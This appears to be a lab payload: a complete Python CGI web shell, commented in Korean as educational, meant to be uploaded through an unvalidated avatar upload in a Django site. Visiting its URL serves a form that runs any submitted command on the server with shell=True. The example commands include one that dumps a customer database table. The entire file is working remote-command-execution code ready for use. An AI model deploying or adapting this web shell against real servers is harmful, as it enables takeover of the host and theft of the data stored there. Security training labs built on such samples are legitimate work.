#!/usr/bin/env python3
# [실습 예시 웹셸 - CGI/.cgi] 교육용 payload.
# 프로필 사진 업로드(검사 없음)로 올린 뒤, 업로드된 그 주소
#   http://<host>/media/avatars/webshell.cgi
# 에 '접근'하면 Django 가 파일 자신을 실행한다(shebang 기반 CGI, 실제 웹셸과 동일).
# 폼에 명령을 입력하면 서버에서 실행해 결과를 돌려준다(외부 연결/리버스 셸 없음).
#   예) whoami ; id ; hostname
#       python3 -c "import sqlite3; print(sqlite3.connect('db.sqlite3').execute('select * from demo_records_democustomer').fetchall())"
# 접근/실행 기록은 서버가 _evidence/exec_access.log 에 자동으로 남긴다.
import warnings
warnings.filterwarnings("ignore", category=DeprecationWarning)  # Python 3.12 cgi 모듈 경고 억제

import cgi
import subprocess

import cgitb
cgitb.enable()


def run(command):
    if not command:
        raise Exception("빈 명령")
    # 셸(/bin/sh -c)을 거쳐 실행한다 -> 따옴표/파이프/공백 있는 명령이 그대로 동작(stderr 포함).
    p = subprocess.Popen(command, shell=True,
                         stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    p.wait()
    out, _ = p.communicate()
    return out.decode("utf-8", "replace")


print("Content-Type: text/html; charset=utf-8")
print()
print("<!DOCTYPE html>")
print("<html>")
print("<head><meta charset='utf-8' /><title>webshell</title></head>")
print("<body>")
print("<form method='post' action='webshell.cgi'>")
print("<input type='text' name='command' />")
print("<input type='submit' value='submit' />")
print("</form>")

form = cgi.FieldStorage()
if 'command' in form:
    cmd = form['command'].value
    print("<font face='monospace'>")
    print("$ %s" % cmd)
    print("<br>")
    for line in run(cmd).split('\n'):
        print(line, "<br>")
    print("</font>")

print("</body>")
print("</html>")
